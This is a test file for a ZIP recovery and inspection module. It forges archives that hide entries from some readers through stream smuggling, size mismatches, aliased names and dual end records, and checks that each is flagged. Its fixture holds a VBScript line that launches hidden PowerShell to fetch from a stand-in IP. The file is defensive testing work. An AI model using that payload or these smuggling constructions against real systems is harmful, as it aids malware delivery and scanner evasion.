'use strict';
// zip-recover.test.js — `ZipRecover` (src/zip-recover.js): a ZIP as the
// programs that open it read it. Damaged archives are rebuilt from their
// local headers; what other readers show (another archive, unlisted
// entries, the other copy of a name) is a view of its own; each oddity is a
// named finding, and archives ordinary writers produce have none.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const zlib = require('node:zlib');
const { loadModules } = require('../helpers/load-bundle.js');
const Z = require('../helpers/zip-damage.js');

const { ZipRecover, JSZip } = loadModules(
  ['vendor/pako.min.js', 'src/constants.js', 'src/decompressor.js', 'src/zip-recover.js', 'vendor/jszip.min.js'],
  { expose: ['ZipRecover', 'JSZip'] });

const EX = path.resolve(__dirname, '..', '..', 'examples');
const read = (rel) => fs.readFileSync(path.join(EX, rel));
const u8 = (b) => new Uint8Array(b.buffer, b.byteOffset, b.byteLength);
// Values made in the module's context, as plain values of this one.
const J = (x) => JSON.parse(JSON.stringify(x));
const keys = (r) => J(r.issues.map(i => i.severity + ':' + i.key));
const rated = (r) => J(r.issues.filter(i => i.severity !== 'info').map(i => i.key));

async function names(bytes) {
  const z = await JSZip.loadAsync(bytes);
  const out = [];
  z.forEach((p, e) => { if (!e.dir) out.push(p); });
  return out.sort();
}

test('a well-formed archive needs nothing: not rebuilt, no finding', () => {
  for (const rel of ['office/example.docm', 'office/example.xlsx', 'java/example.jar', 'archives/example.zip', 'windows-installers/example.msix']) {
    const r = ZipRecover.read(u8(read(rel)));
    assert.ok(r, rel);
    assert.equal(r.rebuilt, false, rel);
    assert.deepEqual(keys(r), [], rel);
    assert.equal(r.start, 0);
  }
});

test('not a ZIP: null, and the cheap gate says no', () => {
  for (const rel of ['office/example.doc', 'pdf/example.pdf', 'pe/example.exe']) {
    const b = u8(read(rel));
    if (ZipRecover.mayHold(b)) assert.equal(ZipRecover.read(b), null, rel);
  }
  assert.equal(ZipRecover.read(new Uint8Array(10)), null);
});

test('cut short: rebuilt from local headers, the cut entry keeps what inflates', async () => {
  const src = read('office/example.docm');
  // Cut in the middle of docProps/core.xml's data.
  const core = Z.central(src).find(x => x.name === 'docProps/core.xml');
  const cutBytes = u8(Z.cut(src, core.at + 30 + core.nameLen + (core.csize >> 1)));
  const r = ZipRecover.read(cutBytes);
  assert.equal(r.rebuilt, true);
  assert.match(r.damaged.join(), /no central directory/);
  assert.deepEqual(rated(r), ['damaged']);
  assert.equal(r.truncated.length, 1);
  const rebuilt = ZipRecover.build(cutBytes, r.entries);
  const got = await names(rebuilt);
  assert.ok(got.includes('word/vbaProject.bin') && got.includes('word/document.xml'), got.join());
  // The cut entry is stored: its readable part, no more.
  const z = await JSZip.loadAsync(rebuilt);
  const text = await z.file('docProps/core.xml').async('string');
  assert.ok(text.length > 0 && text.length < core.usize, String(text.length));
});

test('central directory zeroed, or end record removed: the same files come back', async () => {
  const src = read('java/example.jar');
  const want = await names(src);
  for (const damaged of [Z.zeroCentral(src), Z.dropEnd(src)]) {
    const r = ZipRecover.read(u8(damaged));
    assert.equal(r.rebuilt, true);
    assert.deepEqual(await names(ZipRecover.build(u8(damaged), r.entries)), want);
  }
});

test('data in front: a program is an ordinary stub (info), a script or an image is a polyglot (medium)', () => {
  const a = Z.zip([['readme.txt', 'hello']]);
  const pe = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(510)]);
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), Buffer.alloc(200, 1)]);
  const sh = Buffer.from('#!/bin/sh\nexec java -jar "$0" "$@"\n');
  const cases = [[pe, 'program', 'info'], [png, 'polyglot', 'medium'], [sh, 'script', 'medium']];
  for (const [head, kind, sev] of cases) {
    for (const absolute of [false, true]) {
      const r = ZipRecover.read(u8(Z.prepend(a, head, { absolute })));
      assert.equal(r.rebuilt, false, kind);
      assert.equal(r.prefix.kind, kind);
      assert.equal(r.prefix.len, head.length);
      assert.equal(r.start, head.length);
      assert.deepEqual(keys(r), [sev + ':prefix'], kind + ' ' + absolute);
      assert.equal(r.entries.length, 1);
    }
  }
});

test('two archives one after another: the first is a view of its own (7-Zip opens it)', async () => {
  const first = Z.zip([['invoice.docm', read('office/example.docm'), { store: true }]]);
  const last = Z.zip([['readme.txt', 'nothing to see']]);
  const both = Buffer.concat([first, last]);
  const r = ZipRecover.read(u8(both));
  assert.deepEqual(J(r.entries.map(x => x.name)), ['readme.txt']);
  assert.deepEqual(rated(r), ['concatenated']);
  assert.equal(r.views.length, 1);
  assert.equal(r.views[0].kind, 'archive');
  assert.deepEqual(await names(ZipRecover.build(u8(both), r.views[0].entries)), ['invoice.docm']);
  assert.match(r.issues[0].text, /7-Zip opens the first/);
});

test('an entry the central directory does not list: hidden, analysed as a view', async () => {
  const src = read('java/example.jar');
  const b = Z.hideEntry(src, 'com/evil/Payload.class', 'not really a class');
  const r = ZipRecover.read(u8(b));
  assert.deepEqual(rated(r), ['hidden']);
  assert.deepEqual(J(r.views.map(v => v.kind)), ['hidden']);
  assert.deepEqual(await names(ZipRecover.build(u8(b), r.views[0].entries)), ['com/evil/Payload.class']);
  // JSZip (and so every analyser) does not see it.
  assert.ok(!(await names(b)).includes('com/evil/Payload.class'));
});

test('headers that disagree on a name, and one name used twice', () => {
  const a = Z.zip([['a.txt', 'one'], ['b.txt', 'two']]);
  assert.deepEqual(rated(ZipRecover.read(u8(Z.renameLocal(a, 'b.txt', 'b.exe')))), ['name-mismatch']);
  const dup = Z.zip([['a.txt', 'one'], ['a.txt', 'two']]);
  const r = ZipRecover.read(u8(dup));
  assert.deepEqual(rated(r), ['duplicate']);
  assert.equal(r.views[0].kind, 'shadowed');
  const same = Z.zip([['a.txt', 'one'], ['a.txt', 'one']]);
  assert.deepEqual(keys(ZipRecover.read(u8(same))), ['info:duplicate-same']);
});

test('entries that share bytes (a quoted-overlap bomb) are named and never copied twice', () => {
  const a = Z.zip([['x.txt', 'A'.repeat(5000)]]);
  const c = Z.central(a);
  // A second directory record pointing at the first entry's header.
  const rec = Buffer.from(a.subarray(c[0].cdAt, c[0].cdAt + 46 + c[0].nameLen));
  rec.write('y', 46);
  const cdEnd = c.eocd;
  const b = Buffer.concat([a.subarray(0, cdEnd), rec, a.subarray(cdEnd)]);
  const e = cdEnd + rec.length;
  b.writeUInt16LE(2, e + 8); b.writeUInt16LE(2, e + 10); b.writeUInt32LE(b.readUInt32LE(e + 12) + rec.length, e + 12);
  const r = ZipRecover.read(u8(b));
  assert.ok(rated(r).includes('overlap'), keys(r).join());
  const rebuilt = ZipRecover.build(u8(b), r.entries);
  assert.ok(rebuilt.length < b.length + 200, String(rebuilt.length));
});

test('ordinary writers: Zip64, data descriptors, a comment with PK in it, an archive signed after packing', () => {
  assert.deepEqual(keys(ZipRecover.read(u8(Z.zip([['a.txt', 'x'], ['b/c.txt', 'y']], { zip64: true })))), []);
  assert.deepEqual(keys(ZipRecover.read(u8(Z.zip([['a.txt', 'x', { descriptor: true }], ['b.txt', 'y', { descriptor: true }]])))), []);
  assert.deepEqual(keys(ZipRecover.read(u8(Z.zip([['a.txt', 'x']], { comment: 'PK archive by PKWARE PK\u0003 PK' })))), []);
  // Signed after packing: an updater appends the signature files and writes
  // a new directory; the old one is left as dead bytes.
  const old = Z.zip([['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\n'], ['a/B.class', 'cafe']]);
  const oldEnd = Z.central(old).eocd + 22;
  const sig = Z.zip([['META-INF/SIGNER.SF', 'Signature-Version: 1.0\n']]);
  const sigLocal = sig.subarray(0, Z.central(sig).cdStart);
  const all = Z.zip([['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\n'], ['a/B.class', 'cafe'], ['META-INF/SIGNER.SF', 'Signature-Version: 1.0\n']]);
  const ac = Z.central(all);
  const cd = Buffer.from(all.subarray(ac.cdStart, ac.eocd + 22));
  // Point the new directory's third record at the appended entry.
  const third = ac[2].cdAt - ac.cdStart;
  cd.writeUInt32LE(oldEnd, third + 42);
  const tailAt = oldEnd + sigLocal.length;
  cd.writeUInt32LE(tailAt, cd.length - 22 + 16);
  const signed = Buffer.concat([old.subarray(0, oldEnd), sigLocal, cd]);
  const r = ZipRecover.read(u8(signed));
  assert.deepEqual(rated(r), [], keys(r).join());
});

test('a few stray bytes after the end are noted; a file\'s worth, or ZIP records, are rated', () => {
  const a = Z.zip([['a.txt', 'x']]);
  assert.deepEqual(keys(ZipRecover.read(u8(Buffer.concat([a, Buffer.from('\n')])))), ['info:trailing']);
  assert.deepEqual(keys(ZipRecover.read(u8(Buffer.concat([a, Buffer.alloc(4096, 0x41)])))), ['medium:trailing']);
});

test('a method Loupe does not unpack: the entry is left out of the rebuilt archive and named', async () => {
  const a = Buffer.from(Z.zip([['a.txt', 'x'], ['b.bin', 'y', { store: true }]]));
  const c = Z.central(a);
  a.writeUInt16LE(14, c[1].at + 8); a.writeUInt16LE(14, c[1].cdAt + 10);   // LZMA
  const r = ZipRecover.read(u8(a));
  assert.equal(r.rebuilt, true);
  assert.deepEqual(J(r.unsupported.map(x => x.name)), ['b.bin']);
  assert.deepEqual(await names(ZipRecover.build(u8(a), r.entries)), ['a.txt']);
});

test('forOwnInflater: a broken deflate stream is replaced before SheetJS reads it', async () => {
  const src = read('office/example.xlsx');
  assert.equal(ZipRecover.forOwnInflater(u8(src)), null);
  const bad = Z.breakDeflate(src, '[Content_Types].xml');
  const s = ZipRecover.forOwnInflater(u8(bad));
  assert.deepEqual(J(s.broken), ['[Content_Types].xml']);
  assert.ok(!(await names(s.bytes)).includes('[Content_Types].xml'));
});

test('inflatePart: what a cut stream yields, and whether it ended', () => {
  const data = Buffer.from('x'.repeat(100000) + 'y'.repeat(100000));
  const def = zlib.deflateRawSync(data);
  const whole = ZipRecover.inflatePart(u8(def), 1 << 20);
  assert.equal(whole.length, data.length);
  assert.equal(whole.complete, true);
  const part = ZipRecover.inflatePart(u8(def.subarray(0, def.length >> 1)), 1 << 20);
  assert.ok(part.length > 0 && part.length < data.length);
  assert.equal(part.complete, false);
  const capped = ZipRecover.inflatePart(u8(def), 1000);
  assert.equal(capped.length, 1000);
  assert.equal(capped.capped, true);
});

test('linear and bounded: a file of nothing but local-header signatures', () => {
  const n = 4 * 1024 * 1024;
  const b = new Uint8Array(n);
  for (let i = 0; i + 4 <= n; i += 4) { b[i] = 0x50; b[i + 1] = 0x4B; b[i + 2] = 3; b[i + 3] = 4; }
  const t0 = Date.now();
  const r = ZipRecover.read(b);
  assert.ok(Date.now() - t0 < 5000, 'took ' + (Date.now() - t0) + ' ms');
  assert.ok(r && r.entries.length === 0);
});

// ── Readers the central directory does not speak for ────────────────────────
// Each case below is an archive two kinds of reader open differently; what
// each opener shows was checked with `unzip -l`, Python's zipfile and a
// model of Java's ZipInputStream (its source: local header after local
// header, a deflate entry with a data descriptor ending where its stream
// does).

const EVIL = 'Set s = CreateObject("WScript.Shell")\r\ns.Run "powershell -nop -w hidden -c iwr http://203.0.113.7/x"\r\n';
const NOTES = 'Release notes for version 2.1.\n';

// A deflated entry with a data descriptor whose stream ends early: the
// central directory's size runs on over an unlisted entry.
function streamSmuggle() {
  const hidden = Z.forgeLocal({ name: 'evil.vbs', data: EVIL }).bytes;
  const front = Z.forgeLocal({ name: 'readme.txt', data: NOTES, flags: 8 });
  return Z.forge([{ name: 'readme.txt', data: NOTES, flags: 8, after: hidden, ccsize: front.body.length + 16 + hidden.length }]);
}

test('a streaming reader reads past an entry whose deflate stream ends early: the hidden entry is analysed', async () => {
  const b = streamSmuggle();
  // Readers of the central directory list one file.
  assert.deepEqual(await names(b), ['readme.txt']);
  const r = ZipRecover.read(u8(b));
  assert.equal(r.rebuilt, false);
  assert.ok(rated(r).includes('hidden'), keys(r).join());
  const view = r.views.find(v => v.kind === 'hidden');
  assert.deepEqual(await names(ZipRecover.build(u8(b), view.entries)), ['evil.vbs']);
});

test('a stored entry whose local size is its own but whose central size covers another entry: both read', async () => {
  const hidden = Z.forgeLocal({ name: 'evil.vbs', data: EVIL }).bytes;
  const b = Z.forge([{ name: 'readme.txt', data: NOTES, store: true, after: hidden, ccsize: NOTES.length + hidden.length, cusize: NOTES.length + hidden.length }]);
  const r = ZipRecover.read(u8(b));
  assert.ok(rated(r).includes('header-mismatch') && rated(r).includes('hidden'), keys(r).join());
  const all = [];
  for (const v of r.views) all.push(...await names(ZipRecover.build(u8(b), v.entries)));
  assert.ok(all.includes('evil.vbs'), all.join());
});

test('a central size shorter than the entry\'s stream: the whole entry, as streaming readers inflate it, is a view', async () => {
  const whole = Z.forgeLocal({ name: 'tool.vbs', data: EVIL });
  const b = Z.forge([{ name: 'readme.txt', data: NOTES }, { name: 'tool.vbs', data: EVIL, ccsize: whole.body.length >> 2 }]);
  const r = ZipRecover.read(u8(b));
  assert.ok(rated(r).includes('stream'), keys(r).join());
  const v = r.views.find(x => x.key === 'stream');
  const z = await JSZip.loadAsync(ZipRecover.build(u8(b), v.entries));
  assert.equal(await z.file('tool.vbs').async('string'), EVIL);
});

test('names JSZip files as one (`./a`, `x/../a`): the copy it drops is analysed', async () => {
  for (const alias of ['./invoice.vbs', 'x/../invoice.vbs']) {
    const b = Z.forge([{ name: alias, data: EVIL }, { name: 'invoice.vbs', data: NOTES }]);
    assert.deepEqual(await names(b), ['invoice.vbs']);
    const r = ZipRecover.read(u8(b));
    assert.deepEqual(rated(r), ['duplicate'], alias);
    const z = await JSZip.loadAsync(ZipRecover.build(u8(b), r.views.find(v => v.kind === 'shadowed').entries));
    assert.equal(await z.file('invoice.vbs').async('string'), EVIL, alias);
  }
});

test('a Unicode Path field that renames an entry is named; one that spells a non-ASCII name is not', () => {
  const evil = Z.forge([{ name: 'readme.txt', data: EVIL, cextra: Z.unicodePath('readme.txt', 'readme.vbs') }]);
  assert.deepEqual(rated(ZipRecover.read(u8(evil))), ['unicode-name']);
  // CP437 "café.txt" with its UTF-8 spelling: what Info-ZIP writes.
  const raw = Buffer.from('caf\x82.txt', 'latin1');
  const ok = Z.forge([{ name: raw, cname: raw, lname: raw, data: NOTES, cextra: Z.unicodePath('caf\x82.txt', 'café.txt') }]);
  assert.deepEqual(rated(ZipRecover.read(u8(ok))), []);
});

test('repair from local headers: a forged header inside a deflate stream does not cut the entry short', async () => {
  // A stored block that holds a local header, then the payload.
  const fake = Buffer.concat([Buffer.from([0x50, 0x4B, 3, 4, 20, 0, 0, 0, 0, 0, 0, 0, 0x21, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 7, 0, 0, 0]), Buffer.from('pad.txt')]);
  const decoy = Buffer.concat([Buffer.from("' harmless\r\n"), fake]);
  const stored = Buffer.concat([Buffer.from([0, decoy.length & 0xFF, decoy.length >> 8, ~decoy.length & 0xFF, (~decoy.length >> 8) & 0xFF]), decoy]);
  const data = Buffer.concat([decoy, Buffer.from(EVIL)]);
  const full = Z.forge([{ name: 'readme.txt', data: NOTES }, { name: 'tool.vbs', data, flags: 8, body: Buffer.concat([stored, zlib.deflateRawSync(Buffer.from(EVIL))]) }]);
  const damaged = Z.cut(full, Z.central(full).cdStart);
  const r = ZipRecover.read(u8(damaged));
  assert.equal(r.rebuilt, true);
  const z = await JSZip.loadAsync(ZipRecover.build(u8(damaged), r.entries));
  assert.ok((await z.file('tool.vbs').async('string')).includes('WScript.Shell'));
});

test('repair from local headers: data descriptors with 64-bit sizes, and without a signature', async () => {
  for (const [desc, len] of [['64', 24], ['nosig', 12]]) {
    const a = Z.zip([['tool.vbs', EVIL, { descriptor: true }], ['readme.txt', NOTES]]);
    const c = Z.central(a);
    // Rewrite the first entry's 16-byte descriptor in the other shape.
    const ds = c[0].at + 30 + c[0].nameLen + c[0].csize;
    const dd = a.subarray(ds, ds + 16);
    const crc = dd.readUInt32LE(4), cs = dd.readUInt32LE(8), us = dd.readUInt32LE(12);
    const nd = desc === '64'
      ? Buffer.concat([dd.subarray(0, 8), Buffer.from(new BigUint64Array([BigInt(cs)]).buffer), Buffer.from(new BigUint64Array([BigInt(us)]).buffer)])
      : Buffer.concat([Buffer.from(new Uint32Array([crc, cs, us]).buffer)]);
    assert.equal(nd.length, len);
    const damaged = Buffer.concat([a.subarray(0, ds), nd, a.subarray(ds + 16, c.cdStart)]);
    const r = ZipRecover.read(u8(damaged));
    const z = await JSZip.loadAsync(ZipRecover.build(u8(damaged), r.entries));
    assert.equal(await z.file('tool.vbs').async('string'), EVIL, desc);
    assert.equal(await z.file('readme.txt').async('string'), NOTES, desc);
  }
});

test('a Zip64 end record and the plain one naming different directories: both are read', async () => {
  const a = Z.zip([['evil.vbs', EVIL], ['readme.txt', NOTES]]);
  const c = Z.central(a);
  const pre = a.subarray(0, c.cdStart);
  const evCd = a.subarray(c[0].cdAt, c[1].cdAt), rdCd = a.subarray(c[1].cdAt, c.eocd);
  const recOff = pre.length + evCd.length + rdCd.length;
  const rec = Buffer.alloc(56); rec.writeUInt32LE(0x06064b50, 0); rec.writeBigUInt64LE(44n, 4);
  rec.writeBigUInt64LE(1n, 24); rec.writeBigUInt64LE(1n, 32); rec.writeBigUInt64LE(BigInt(evCd.length), 40); rec.writeBigUInt64LE(BigInt(pre.length), 48);
  const loc = Buffer.alloc(20); loc.writeUInt32LE(0x07064b50, 0); loc.writeBigUInt64LE(BigInt(recOff), 8); loc.writeUInt32LE(1, 16);
  const end = Buffer.alloc(22); end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(1, 8); end.writeUInt16LE(1, 10);
  end.writeUInt32LE(rdCd.length, 12); end.writeUInt32LE(pre.length + evCd.length, 16);
  const b = Buffer.concat([pre, evCd, rdCd, rec, loc, end]);
  const r = ZipRecover.read(u8(b));
  const seen = J(r.entries.map(x => x.name));
  for (const v of r.views) seen.push(...await names(ZipRecover.build(u8(b), v.entries)));
  assert.ok(seen.includes('evil.vbs') && seen.includes('readme.txt'), seen.join());
});

test('benign twins: a JAR full of data descriptors, a stored and a deflated archive read alike by every reader', () => {
  for (const rel of ['java/example.jar', 'java/stealer-loader.jar', 'office/example.docm']) {
    const r = ZipRecover.read(u8(read(rel)));
    assert.deepEqual(keys(r), [], rel);
    assert.equal(r.views.length, 0, rel);
  }
  const b = Z.forge([{ name: 'a.txt', data: NOTES, store: true }, { name: 'b.txt', data: EVIL, flags: 8 }, { name: './c/', data: '' }]);
  assert.deepEqual(rated(ZipRecover.read(u8(b))), []);
});

test('a row written when the archive is read says what Loupe lists, never that it analysed what the contents scan has not reached', () => {
  const src = read('java/example.jar');
  const cases = {
    hidden: Z.hideEntry(src, 'com/evil/Payload.class', 'not really a class'),
    duplicate: Z.zip([['a.txt', 'one'], ['a.txt', 'two']]),
    'name-mismatch': Z.renameLocal(Z.zip([['a.txt', 'one'], ['b.txt', 'two']]), 'b.txt', 'b.exe'),
    concatenated: Buffer.concat([Z.zip([['x.txt', 'first']]), Z.zip([['readme.txt', 'nothing to see']])]),
    hollow: Z.forge([{ name: 'readme.txt', data: 'hello\n' }, { name: 'run.js', data: 'WScript.Echo(1)\n', extAttr: 0x10 }]),
  };
  for (const [key, bytes] of Object.entries(cases)) {
    const r = ZipRecover.read(u8(bytes));
    const row = r.issues.find(i => i.key === key);
    assert.ok(row, key + ': ' + keys(r).join());
    assert.match(row.text, /Loupe lists/, key);
    assert.ok(!/analysed/.test(row.text), key + ': ' + row.text);
  }
});
